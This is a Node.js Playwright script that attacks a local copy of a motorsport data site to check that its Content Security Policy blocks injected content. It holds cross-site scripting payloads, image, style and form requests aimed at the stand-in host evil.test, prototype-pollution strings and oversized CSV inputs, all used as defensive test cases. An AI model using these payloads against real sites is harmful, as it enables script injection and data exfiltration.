// Attacks a local copy of the site and counts what gets through. Nothing here touches the live site:
// the browser can reach only this computer, and every other address is answered by this script.
//
// Usage: node attack.cjs [path to docs] [name for the results file]

const { chromium } = require('playwright');
const fs = require('fs'), http = require('http'), os = require('os'), path = require('path');

const DOCS = path.resolve(process.argv[2] ?? path.join(__dirname, '../../docs')), NAME = process.argv[3] ?? 'after';
const EVIL = 'https://evil.test/'; // a reserved name that can never be a real site
const MARKUP = '<img src=x onerror="window.pwned=1"><script>window.pwned=1</script>';
const TYPES = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.json': 'application/json', '.svg': 'image/svg+xml' };
const TOOLS = fs.readdirSync(DOCS).filter(d => fs.existsSync(path.join(DOCS, d, 'index.html')) && !['security', 'projects'].includes(d)).map(d => `${d}/`);
const PAGES = ['', '404.html', 'security/', 'projects/', 'projects/pit-stop-prediction/', ...TOOLS];
const LIVE = TOOLS.filter(t => fs.readFileSync(path.join(DOCS, t, 'index.html'), 'utf8').includes('connect-src \'self\' https://api.openf1.org'));

// What an attacker would add to a page if they found a way to write to it.
const INJECTIONS = {
  'Script written into the page': '<script>window.pwned=1</script>',
  'Script in an event handler': '<img src=x onerror="window.pwned=1">',
  'Script in a link': '<a id="go" href="javascript:window.pwned=1">x</a>',
  'Script from another site': `<script src="${EVIL}a.js"></script>`,
  'Image that reports the visit': `<img src="${EVIL}a.png">`,
  'Styles from another site': `<link rel="stylesheet" href="${EVIL}a.css">`,
  'Style that reports the visit': `<div style="background:url(${EVIL}b);height:9px">x</div>`,
  'Another site in a frame': `<iframe src="${EVIL}f"></iframe>`,
  'Form that posts elsewhere': `<form id="go" action="${EVIL}p"><input name="a" value="1"></form>`,
  'Every link sent elsewhere': `<base href="${EVIL}">`,
};
const LINKS = ['%', '%E0%A4%A', MARKUP, '../../../x', '__proto__', 'constructor-constructor-1e9', '11276-__proto__-1', '999999999999-VER--5', '-', 'A'.repeat(20000)];

const eachText = change => rows => rows.map(row => Object.fromEntries(Object.entries(row).map(([k, v]) => [k, change(k, v)])));
const ANSWERS = {
  'Markup in names': eachText((k, v) => typeof v === 'string' && !/^(date.*|flag|scope|compound|session_name)$/.test(k) ? k + MARKUP : v),
  'Markup in every text': eachText((k, v) => typeof v === 'string' && !k.startsWith('date') ? k + MARKUP : v),
  'Lap 200 million': rows => rows.map((row, i) => i > 1 ? row : Object.fromEntries(Object.entries(row).map(([k, v]) => [k, /^(lap_number|lap_end|tyre_age_at_start)$/.test(k) ? 2e8 : v]))),
  'The wrong shape': () => ({ detail: MARKUP }),
  'Nothing filled in': eachText((k, v) => /^(session_key|driver_number)$/.test(k) ? v : null),
};

const HEAD = 'Speed,LapDistPct,Brake,Throttle,SteeringWheelAngle';
const lapFile = (n, extra = '', values = '') => `${HEAD}${extra}\n${Array.from({ length: n }, (_, i) => `50,${(i / (n - 1)).toFixed(7)},0,1,0${values}`).join('\n')}`;
const FILES = {
  'Markup in the file name': [lapFile(6000), `${MARKUP.replaceAll('/', '_')}.csv`],
  'Columns named after JavaScript internals': [lapFile(6000, ',__proto__,constructor,toString', ',1,1,1')],
  'Empty': [''],
  'Not text': ['\0\xff'.repeat(5e4)],
  '900,000 rows': [lapFile(900000)],
  '21 MB': ['x'.repeat(21e6)],
  '200,000 columns': [`${HEAD}${','.repeat(2e5)}\n${`50,0,0,1,0${','.repeat(2e5)}\n`.repeat(50)}`],
  '7.5 million cells': [`${HEAD}${Array.from({ length: 3000 }, (_, i) => `,c${i}`).join('')}\n${`50,0,0,1,0${',1'.repeat(3000)}\n`.repeat(2500)}`],
  'Numbers too large': [`${HEAD}\n${'1e999,0,0,1,0\n'.repeat(200)}`],
  'A car that never moves': [lapFile(6000).replaceAll('\n50,', '\n0,')],
};

const saved = {};
for (const file of fs.readdirSync(path.join(DOCS, 'assets/saved'))) {
  const { fields, rows } = JSON.parse(fs.readFileSync(path.join(DOCS, 'assets/saved', file)));
  saved[file.replace('.json', '')] = rows.map(row => Object.fromEntries(fields.map((k, i) => [k, row[i]])));
}
// Answers as OpenF1 would, from the saved race, after `change`.
function openf1(route, url, change) {
  const query = Object.fromEntries(url.searchParams), key = query.session_key ? `-${query.session_key}` : '';
  const rows = (saved[url.pathname.split('/').pop() + key] ?? [])
    .filter(row => Object.entries(query).every(([k, v]) => !(k in row) || k === 'session_key' || k === 'year' || String(row[k]) === v));
  return route.fulfill({ json: change(rows), headers: { 'access-control-allow-origin': '*' } });
}

const server = http.createServer((request, response) => {
  let file = path.join(DOCS, decodeURIComponent(new URL(request.url, 'http://x').pathname).replace('/motorsport-data-science', ''));
  if (file.endsWith(path.sep)) file += 'index.html';
  fs.readFile(file, (error, body) => response.writeHead(error ? 404 : 200, { 'content-type': TYPES[path.extname(file)] ?? 'application/octet-stream' }).end(body));
});

const pause = ms => new Promise(done => setTimeout(done, ms));
async function atOnce(jobs, run, count) {
  const queue = [...jobs];
  await Promise.all(Array.from({ length: count }, async () => { while (queue.length) await run(...queue.shift()); }));
}

(async () => {
  await new Promise(done => server.listen(0, '127.0.0.1', done));
  const site = `http://127.0.0.1:${server.address().port}/motorsport-data-science/`, browser = await chromium.launch();
  const results = [];
  const record = (test, attack, page, got) => results.push({ test, attack, page: page || 'home', got });

  async function visit(where, { change = rows => rows, rewrite } = {}, act) {
    const context = await browser.newContext({ viewport: { width: 1280, height: 800 } }), page = await context.newPage(), seen = { sent: false, errors: [] };
    page.on('pageerror', error => seen.errors.push(String(error).slice(0, 120)));
    await context.route(url => url.hostname !== '127.0.0.1', (route, request) => {
      const url = new URL(request.url());
      if (url.hostname === 'api.openf1.org') return openf1(route, url, change);
      if (url.hostname === 'evil.test') seen.sent = true;
      return route.fulfill({ body: 'window.pwned=1', contentType: 'text/javascript', headers: { 'access-control-allow-origin': '*' } });
    });
    if (rewrite) await context.route(url => url.hostname === '127.0.0.1' && /(\/|\.html)$/.test(url.pathname), async route => {
      const response = await route.fetch();
      await route.fulfill({ response, body: rewrite(await response.text()) });
    });
    await page.goto(site + where, { waitUntil: 'load' });
    const said = await act(page, seen);
    // A page that has frozen cannot answer.
    const ran = await Promise.race([page.evaluate(() => Boolean(window.pwned) || document.baseURI.includes('evil')).catch(() => true), pause(20000).then(() => 'frozen')]);
    await Promise.race([context.close(), pause(2000)]);
    return ran === 'frozen' ? 'frozen' : ran ? 'code ran' : seen.sent ? 'data sent' : seen.errors.length ? `script stopped: ${seen.errors[0]}` : said ?? 'held';
  }

  // The same attacks with the security policy taken out show that the test can see one succeed.
  for (const [test, policy] of [['Injection', true], ['Injection, policy removed', false]]) {
    await atOnce(PAGES.flatMap(page => Object.entries(INJECTIONS).map(attack => [page, ...attack])), async (where, attack, html) => {
      const rewrite = text => {
        if (!policy) text = text.replace(/<meta http-equiv="Content-Security-Policy"[^>]*>/, '');
        return html.startsWith('<base') ? text.replace('<title>', `${html}<title>`) : text.replace('</main>', () => `${html}</main>`);
      };
      record(test, attack, where, await visit(where, { rewrite }, async page => {
        await page.evaluate(() => { const e = document.getElementById('go'); e?.submit ? e.submit() : e?.click(); }).catch(() => {});
        await pause(300);
      }));
    }, 8);
  }

  await atOnce(PAGES.flatMap(page => LINKS.map(link => [page, link])), async (where, link) =>
    record('Link', link.slice(0, 40), where, await visit(`${where}#${link}`, {}, () => pause(500))), 8);

  await atOnce(LIVE.flatMap(page => Object.entries(ANSWERS).map(answer => [page, ...answer])), async (where, attack, change) =>
    record('Data service', attack, where, await visit(where, { change }, () => pause(5000))), 5);

  const folder = fs.mkdtempSync(path.join(os.tmpdir(), 'laps-'));
  await atOnce(Object.entries(FILES).map(([name, file], i) => [name, i, ...file]), async (attack, i, text, name = 'lap.csv') => {
    const own = path.join(folder, String(i));
    fs.mkdirSync(own);
    const files = [path.join(own, name), path.join(own, 'good.csv')];
    fs.writeFileSync(files[0], text);
    fs.writeFileSync(files[1], lapFile(6100));
    record('Lap file', attack, 'lap-comparison/', await visit('lap-comparison/', {}, async page => {
      await pause(800);
      await page.setInputFiles('input[type=file]', files);
      const done = await page.waitForFunction(() => !/^(Loading|Reading)/.test(document.getElementById('message').textContent), null, { timeout: 30000 }).catch(() => null);
      return done ? undefined : 'frozen';
    }));
  }, 3);
  fs.rmSync(folder, { recursive: true });

  const tests = {};
  for (const r of results) {
    const t = tests[r.test] ??= { tried: 0, held: 0, failed: [] };
    t.tried++;
    if (r.got === 'held') t.held++; else if (!r.test.endsWith('removed')) t.failed.push(`${r.page} | ${r.attack} | ${r.got}`);
  }
  for (const t of Object.values(tests)) t.failed.sort();
  fs.mkdirSync(path.join(__dirname, 'results'), { recursive: true });
  fs.writeFileSync(path.join(__dirname, 'results', `${NAME}.json`), `${JSON.stringify({ pages: PAGES.length, tests }, null, 2)}\n`);
  console.log(JSON.stringify(tests, null, 1));
  await browser.close();
  server.close();
})();
